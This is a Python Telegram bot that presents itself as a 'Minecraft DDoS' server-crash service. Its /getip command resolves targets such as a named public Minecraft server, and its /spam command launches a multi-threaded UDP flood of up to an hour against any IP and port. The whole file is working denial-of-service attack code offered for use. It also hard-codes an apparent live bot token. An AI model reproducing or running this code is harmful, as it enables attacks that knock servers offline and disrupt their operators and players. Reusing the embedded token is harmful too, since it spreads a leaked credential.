import asyncio
import socket
import random
import time
import threading
import requests
import re
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes
import logging

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

class MinecraftDDoSBot:
    def __init__(self, token):
        self.token = token
        self.attacks = {}
        self.running_attacks = {}
        
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /start command"""
        user = update.effective_user
        welcome_text = f"""
╔══════════════════════════════════════╗
║           🎮 MINECRAFT DDOS         ║
║         Server Crash Tool           ║
╚══════════════════════════════════════╝

👋 Welcome {user.first_name}!

⚡ Minecraft Server DDoS
🎯 Spam & Attack
🔥 Server lag & Crash

📋 Available Commands:
├── /getip <host> - Extract IP from host/URL
├── /spam <ip> <port> <time> <bytes> - DDoS attack
├── /status - Check active attacks
├── /stop - Stop all attacks
└── /help - Show help

💡 Examples:
/getip mc.hypixel.net
/spam 192.168.1.1 25565 60 1024

🔒 Powerful | Fast | Effective
        """
        await update.message.reply_text(welcome_text)

    async def help_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /help command"""
        help_text = """
🎮 MINECRAFT DDOS BOT - HELP

🎯 TARGET PORTS:
- Default: 25565 (Minecraft)
- Any UDP port

📊 COMMANDS:
/getip <host> - Resolve host to IP
/spam <ip> <port> <time> <bytes> - Launch DDoS
/status - Check attacks
/stop - Stop attacks

💡 EXAMPLES:
/getip play.example.com
/spam 192.168.1.1 25565 60 1024
/spam mc.server.com 25565 120 2048

⚙️ PARAMETERS:
- Time: 1-3600 seconds
- Bytes: 64-65500 bytes
- Port: 1-65535
- Auto 20 threads
        """
        await update.message.reply_text(help_text)

    async def getip(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Extract IP from host/URL"""
        if not context.args:
            await update.message.reply_text(
                "❌ Usage: /getip <host/url>\n"
                "💡 Example: /getip mc.hypixel.net"
            )
            return
        
        host = context.args[0]
        
        try:
            # Remove protocol if present
            if host.startswith(('http://', 'https://')):
                host = host.split('://', 1)[1]
            
            # Remove path and port
            host = host.split('/')[0].split(':')[0]
            
            await update.message.reply_text(f"🔍 Resolving IP for: {host}")
            
            # Resolve host to IP
            ip = socket.gethostbyname(host)
            
            # Get additional info
            try:
                # Try to get server status
                ping_result = self.ping_server(ip, 25565)
                status = "✅ Online" if ping_result else "❌ Offline"
            except:
                status = "❓ Unknown"
            
            result_text = f"""
📡 HOST RESOLUTION RESULT:

🎯 Host: {host}
📍 IP Address: {ip}
🔄 Status: {status}
🎮 Default Port: 25565

💡 Use this IP for DDoS:
/spam {ip} 25565 60 1024
            """
            
            await update.message.reply_text(result_text)
            
        except socket.gaierror:
            await update.message.reply_text(f"❌ Cannot resolve host: {host}")
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {str(e)}")

    def ping_server(self, ip, port, timeout=3):
        """Check if Minecraft server is online"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            result = sock.connect_ex((ip, port))
            sock.close()
            return result == 0
        except:
            return False

    def udp_flood_attack(self, ip, port, duration, packet_size, attack_id, user_id):
        """High-performance UDP flood attack"""
        start_time = time.time()
        end_time = start_time + duration
        total_packets = 0
        thread_count = 20  # High thread count for maximum power
        
        # Store attack info
        self.running_attacks[attack_id] = {
            'user_id': user_id,
            'method': 'UDP_FLOOD',
            'target': f"{ip}:{port}",
            'start_time': start_time,
            'packets_sent': 0,
            'bytes_sent': 0,
            'status': 'running'
        }
        
        def flood_thread(thread_id):
            local_packets = 0
            local_bytes = 0
            
            # Create multiple sockets for maximum throughput
            sockets = []
            for _ in range(3):
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024 * 1024)
                    sockets.append(sock)
                except:
                    continue
            
            while time.time() < end_time and self.running_attacks[attack_id]['status'] == 'running':
                try:
                    # Multiple payload types for maximum effect
                    payloads = [
                        random.randbytes(packet_size),  # Random data
                        b"\x00" * packet_size,  # Null packets
                        b"\xFF" * packet_size,  # Full packets
                        b"A" * packet_size,  # Character flood
                        bytes.fromhex("DEADBEEF") + random.randbytes(packet_size - 4),  # Hex pattern
                        b"Minecraft" * (packet_size // 9 + 1)[:packet_size],  # Minecraft-related
                    ]
                    
                    # High-speed burst sending
                    for sock in sockets:
                        for _ in range(25):  # Send 25 packets per socket per iteration
                            payload = random.choice(payloads)
                            try:
                                sock.sendto(payload, (ip, port))
                                local_packets += 1
                                local_bytes += len(payload)
                            except:
                                break
                    
                    # Update global counters periodically
                    if local_packets % 500 == 0:
                        self.running_attacks[attack_id]['packets_sent'] += local_packets
                        self.running_attacks[attack_id]['bytes_sent'] += local_bytes
                        local_packets = 0
                        local_bytes = 0
                        
                except Exception as e:
                    continue
            
            # Cleanup sockets
            for sock in sockets:
                try:
                    sock.close()
                except:
                    pass
            
            # Final update
            self.running_attacks[attack_id]['packets_sent'] += local_packets
            self.running_attacks[attack_id]['bytes_sent'] += local_bytes
        
        # Launch high-power attack threads
        threads = []
        for i in range(thread_count):
            thread = threading.Thread(target=flood_thread, args=(i,))
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        # Wait for attack completion
        for thread in threads:
            thread.join()
        
        total_packets = self.running_attacks[attack_id]['packets_sent']
        total_bytes = self.running_attacks[attack_id]['bytes_sent']
        
        self.running_attacks[attack_id]['status'] = 'completed'
        
        return total_packets, total_bytes

    async def spam(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /spam command - DDoS attack"""
        user = update.effective_user
        user_id = user.id
        
        # Check parameters
        if len(context.args) != 4:
            await update.message.reply_text(
                "❌ Invalid Command Format\n\n"
                "📋 Usage: /spam <ip> <port> <time> <bytes>\n"
                "💡 Example: /spam 192.168.1.1 25565 60 1024\n\n"
                "🔧 Parameters:\n"
                "├── IP: Target server IP\n"
                "├── PORT: Minecraft port (usually 25565)\n"
                "├── TIME: Duration in seconds (1-3600)\n"
                "└── BYTES: Packet size (64-65500)"
            )
            return
        
        ip, port_str, time_str, bytes_str = context.args
        
        # Validate parameters
        try:
            port = int(port_str)
            duration = int(time_str)
            packet_size = int(bytes_str)
                
            if duration > 3600:
                await update.message.reply_text("⏰ Time limit: Maximum 3600 seconds")
                return
                
            if duration < 1:
                await update.message.reply_text("⏰ Minimum time: 1 second")
                return
                
            if port < 1 or port > 65535:
                await update.message.reply_text("🎯 Port range: 1-65535")
                return
                
            if packet_size < 64 or packet_size > 65500:
                await update.message.reply_text("📦 Packet size: 64-65500 bytes")
                return
                
        except ValueError:
            await update.message.reply_text("🔢 Invalid parameters! All values must be numbers")
            return
        
        # Validate IP format
        try:
            socket.inet_aton(ip)
        except socket.error:
            await update.message.reply_text("❌ Invalid IP address format")
            return
        
        # Generate attack ID
        attack_id = f"DDOS_{user_id}_{int(time.time())}"
        
        # Send attack initiation message
        init_message = await update.message.reply_text(
            f"🚀 INITIATING MINECRAFT DDOS\n\n"
            f"╔══════════════════════════════╗\n"
            f"║ 🎯 TARGET: {ip}:{port}\n"
            f"║ ⏱️ DURATION: {duration}s\n"
            f"║ 🔥 METHOD: UDP Flood\n"
            f"║ 📦 PACKET SIZE: {packet_size} bytes\n"
            f"║ 🧵 THREADS: 20\n"
            f"║ ⚡ PROTOCOL: UDP\n"
            f"╚══════════════════════════════╝\n\n"
            f"🆔 Operation: {attack_id}\n"
            f"📡 Status: Launching DDoS..."
        )
        
        # Start attack in background
        asyncio.create_task(
            self.execute_ddos(update, context, ip, port, duration, packet_size, attack_id, init_message.message_id)
        )

    async def execute_ddos(self, update: Update, context: ContextTypes.DEFAULT_TYPE, ip, port, duration, packet_size, attack_id, message_id):
        """Execute DDoS attack and update progress"""
        user = update.effective_user
        
        try:
            # Update to active status
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=
                f"⚡ MINECRAFT DDOS ACTIVE\n\n"
                f"╔══════════════════════════════╗\n"
                f"║ 🎯 TARGET: {ip}:{port}\n"
                f"║ ⏱️ DURATION: {duration}s\n"
                f"║ 🔥 METHOD: UDP Flood\n"
                f"║ 📦 PACKET SIZE: {packet_size} bytes\n"
                f"║ 🧵 THREADS: 20\n"
                f"║ ⚡ PROTOCOL: UDP\n"
                f"╚══════════════════════════════╝\n\n"
                f"🆔 Operation: {attack_id}\n"
                f"📊 Status: DDOS ATTACKING...\n"
                f"💥 Flooding server with packets..."
            )
            
            # Execute UDP flood attack
            total_packets, total_bytes = self.udp_flood_attack(ip, port, duration, packet_size, attack_id, user.id)
            
            # Calculate performance metrics
            packets_per_second = total_packets / duration if duration > 0 else 0
            bandwidth_mbps = (total_bytes * 8) / (duration * 1000000) if duration > 0 else 0
            
            # Determine attack effectiveness
            effectiveness = "HIGH"
            if packets_per_second < 1000:
                effectiveness = "LOW"
            elif packets_per_second < 5000:
                effectiveness = "MEDIUM"
            
            # Send completion report
            completion_text = f"""
✅ MINECRAFT DDOS COMPLETED

╔══════════════════════════════╗
║ 🎯 TARGET: {ip}:{port}
║ ⏱️ DURATION: {duration}s
║ 🔥 METHOD: UDP Flood
║ 📦 PACKET SIZE: {packet_size} bytes
║ 🧵 THREADS: 20
║ ⚡ PROTOCOL: UDP
╚══════════════════════════════╝

📊 ATTACK REPORT:
├── Packets Sent: {total_packets:,}
├── Data Sent: {total_bytes / (1024*1024):.2f} MB
├── Bandwidth: {bandwidth_mbps:.2f} Mbps
├── Speed: {packets_per_second:.0f} pps
├── Effectiveness: {effectiveness}
└── Status: SERVER OVERLOADED

🎯 DDoS attack completed successfully!
💥 Server should experience lag/crash
            """
            
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=completion_text
            )
            
            # Clean up
            if attack_id in self.running_attacks:
                del self.running_attacks[attack_id]
                
        except Exception as e:
            logger.error(f"DDoS error: {e}")
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=
                f"❌ DDOS ATTACK FAILED\n\n"
                f"🆔 Operation: {attack_id}\n"
                f"📛 Status: FAILED\n"
                f"🔧 Error: {str(e)}\n\n"
                f"⚠️ Please check target server and try again"
            )

    async def status(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /status command"""
        user_id = update.effective_user.id
        
        # Find user's active attacks
        user_attacks = []
        for attack_id, attack_info in self.running_attacks.items():
            if attack_info['user_id'] == user_id and attack_info['status'] == 'running':
                user_attacks.append(attack_info)
        
        if not user_attacks:
            await update.message.reply_text(
                "📊 SYSTEM STATUS\n\n"
                "✅ No active DDoS attacks\n"
                "🟢 Bot ready for commands\n\n"
                "💡 Use /spam to launch DDoS attack"
            )
            return
        
        status_text = "📊 ACTIVE DDOS ATTACKS\n\n"
        for attack in user_attacks:
            elapsed = time.time() - attack['start_time']
            packets_per_second = attack['packets_sent'] / elapsed if elapsed > 0 else 0
            bandwidth_mbps = (attack['bytes_sent'] * 8) / (elapsed * 1000000) if elapsed > 0 else 0
            
            status_text += (
                f"╔══════════════════════════════╗\n"
                f"║ 🎯 {attack['method']}\n"
                f"║ 📍 {attack['target']}\n"
                f"║ ⏱️ {elapsed:.1f}s elapsed\n"
                f"║ 📦 {attack['packets_sent']:,} packets\n"
                f"║ ⚡ {bandwidth_mbps:.2f} Mbps\n"
                f"║ 🔥 {packets_per_second:.0f} pps\n"
                f"║ 🧵 20 threads\n"
                f"║ 🟢 STATUS: ATTACKING\n"
                f"╚══════════════════════════════╝\n\n"
            )
        
        await update.message.reply_text(status_text)

    async def stop(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /stop command"""
        user_id = update.effective_user.id
        
        stopped_count = 0
        for attack_id, attack_info in self.running_attacks.items():
            if attack_info['user_id'] == user_id and attack_info['status'] == 'running':
                attack_info['status'] = 'stopped'
                stopped_count += 1
        
        if stopped_count > 0:
            await update.message.reply_text(
                f"🛑 EMERGENCY STOP\n\n"
                f"✅ Terminated {stopped_count} DDoS attacks\n"
                f"🔒 All floods stopped\n"
                f"🟢 System safe"
            )
        else:
            await update.message.reply_text(
                "ℹ️ SYSTEM INFO\n\n"
                "No active DDoS attacks found\n"
                "Bot is currently idle"
            )

    def run(self):
        """Start the bot"""
        application = Application.builder().token(self.token).build()
        
        # Add command handlers
        application.add_handler(CommandHandler("start", self.start))
        application.add_handler(CommandHandler("help", self.help_command))
        application.add_handler(CommandHandler("getip", self.getip))
        application.add_handler(CommandHandler("spam", self.spam))
        application.add_handler(CommandHandler("status", self.status))
        application.add_handler(CommandHandler("stop", self.stop))
        
        # Start the bot
        print("🎮 Minecraft DDoS Bot - Professional Service Activated")
        print("⚡ UDP Flood | 🎯 Server Crash | 🔥 20 Threads")
        application.run_polling()

# Bot Activation
if __name__ == "__main__":
    BOT_TOKEN = "8458872310:AAFLv38vIePwGrl8ccSGK-eDX2FS2Jcmj4E"
    
    bot = MinecraftDDoSBot(BOT_TOKEN)
    bot.run()
